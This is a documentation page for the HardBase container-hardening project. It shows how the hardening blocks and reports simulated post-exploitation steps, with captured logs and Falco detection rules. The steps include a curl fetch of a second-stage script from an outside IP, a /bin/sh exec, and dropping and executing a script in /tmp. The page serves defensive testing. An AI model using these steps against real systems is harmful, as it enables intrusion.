# Detection demonstration: an RCE against a HardBase container

[日本語](detection-demo.ja.md)

This page shows HardBase defending a service that is **deliberately vulnerable**. We simulate
what an attacker's payload does *after* a buffer-overflow / RCE inside the service, and we
capture what the hardening blocks and what the monitor reports. Every log below is real output
captured in this repository.

> The vulnerable service is a throwaway demo built only for this test. It is **not** part of
> the shipped images — a HardBase product repository should never contain a service with an
> intentional command-execution endpoint.

## The scenario

An attacker has found a memory-corruption bug in a web service and achieved RCE. Their payload
now tries the usual post-exploitation moves:

1. **Download a second stage** — `curl http://203.0.113.7/x.sh` (and fall back to `/bin/sh`).
2. **Drop code to disk and run it** — `echo` a script to `/app`, `/etc`, then `/tmp`, and
   execute it.

The service runs as a normal HardBase container: built on `base-static`, read-only root, all
capabilities dropped, `no-new-privileges`, and `/tmp` mounted `noexec,nosuid,nodev` — exactly
the `x-hardening` profile the full-stack example uses.

## What the hardening does

The payload reports the outcome of each step. Captured from the running container:

```text
[BLOCKED] exec curl http://203.0.113.7/x.sh -> exec: "curl": executable file not found in $PATH
[BLOCKED] exec /bin/sh -c 'id'              -> fork/exec /bin/sh: no such file or directory
[BLOCKED] write code to /app/x.sh           -> open /app/x.sh: read-only file system
[BLOCKED] write code to /etc/x.sh           -> open /etc/x.sh: read-only file system
[RAN]     write code to /tmp/x.sh           -> ok
[BLOCKED] exec /tmp/x.sh                     -> fork/exec /tmp/x.sh: permission denied
```

| Attacker step | Result | Why |
| --- | --- | --- |
| `exec curl …` | blocked | `curl` is not in the image |
| `exec /bin/sh …` | blocked | no shell in the image |
| write to `/app`, `/etc` | blocked | read-only root filesystem |
| write to `/tmp` | **succeeds** | `/tmp` is the one writable path (tmpfs) |
| `exec /tmp/x.sh` | blocked | `/tmp` is mounted `noexec` |

The one thing the attacker *can* do — write a file to `/tmp` — leads nowhere: the file cannot
be executed, and it is gone when the container restarts. No second stage, no shell, nothing
persisted, nothing executed.

## What the monitor reports

### sentinel (always on, no kernel support needed)

`sentinel` watches the Docker event stream through the read-only socket proxy. It reports an
`exec` into any HardBase container at `high` severity — the attempt is logged even though the
container has no shell for it to land in. Real events captured while probing the demo:

```json
{"time":"...","type":"detection.container_exec","severity":"high","source":"docker",
 "rule":"exec-into-container","message":"Unexpected exec into a HardBase container: vuln-demo",
 "container":{"name":"vuln-demo","image":"hardbase/vuln-demo:dev"},"process":{"cmdline":"/bin/sh "}}
{"time":"...","type":"detection.container_exec","severity":"high","source":"docker",
 "rule":"exec-into-container","container":{"name":"vuln-demo"},"process":{"cmdline":"/tmp/x.sh "}}
```

The same, captured live against the full-stack example — an operator tries a shell, then
`curl`, then starts an image with its hardening removed, and each attempt appears in the
`sentinel` stream:

![sentinel reporting exec attempts and a hardening violation in real time](assets/demo.gif)

Starting a HardBase image with its hardening removed is reported too:

```json
{"type":"detection.hardening_violation","severity":"high","source":"docker",
 "container":{"name":"demo-violation"},
 "details":{"violations":"rootfs_writable,runs_as_root,no_new_privileges_missing"}}
```

### Falco (optional, catches the *in-container* attempts)

The steps above happen **inside** the service process, so the Docker event stream does not see
them — that is Falco's job. The rules that match this attack are generated from `policy.yaml`
and shipped in [`policies/falco/hardbase_rules.yaml`](../policies/falco/hardbase_rules.yaml):

| Attacker step | Falco rule | Severity |
| --- | --- | --- |
| failed `execve` of `curl` / `/bin/sh` | `HardBase Failed Exec` | error |
| executing a file from `/tmp` | `HardBase Fileless Or Tmp Execution` | critical |
| a write outside `writable` paths | `HardBase <svc> Unexpected File Write` | error |
| a connection outside `egress` | `HardBase <svc> Unexpected Egress` | critical |

The rules load cleanly alongside Falco's default rule set:

```text
/etc/falco/rules.d/hardbase_rules.yaml | schema validation: ok
/etc/falco/rules.d/hardbase_rules.yaml: Ok, with warnings
```

## Honest note on the test environment

Falco's kernel probe could **not** be started in the cloud container used for this test. The
modern eBPF engine needs to raise the locked-memory limit, which this sandbox does not permit:

```text
Opening 'syscall' source with modern BPF probe.
[libs]: libpman: unable to bump RLIMIT_MEMLOCK to RLIM_INFINITY (errno: 1 | message: Operation not permitted)
An error occurred in an event source, forcing termination...
Error: unable to configure the libpman state.
```

So, in this environment:

- **Live-tested:** the hardening outcomes above, and the `sentinel` `detection.container_exec`
  and `detection.hardening_violation` events (these come from the Docker event stream and need
  no eBPF).
- **Load-validated only:** the Falco rules that catch the in-container `curl`/`sh`/`/tmp`
  attempts. Their syntax and loading are verified, but capturing live Falco alerts for this
  attack needs a regular Linux host with eBPF/BTF (kernel 5.8+) and permission to run a
  privileged container, where `docker compose --profile falco up -d` enables them.

## Reproduce it

On an eBPF-capable Linux host, build a small service with a command-execution endpoint on a
`base-static` image using the same `x-hardening` profile, enable Falco, and trigger the
endpoint:

```sh
cd examples/full-stack
docker compose --profile falco up -d
# drive the vulnerable endpoint, then:
docker compose logs sentinel | grep detection   # exec + hardening violations
docker compose logs falco                        # in-container failed-exec / tmp-exec alerts
```
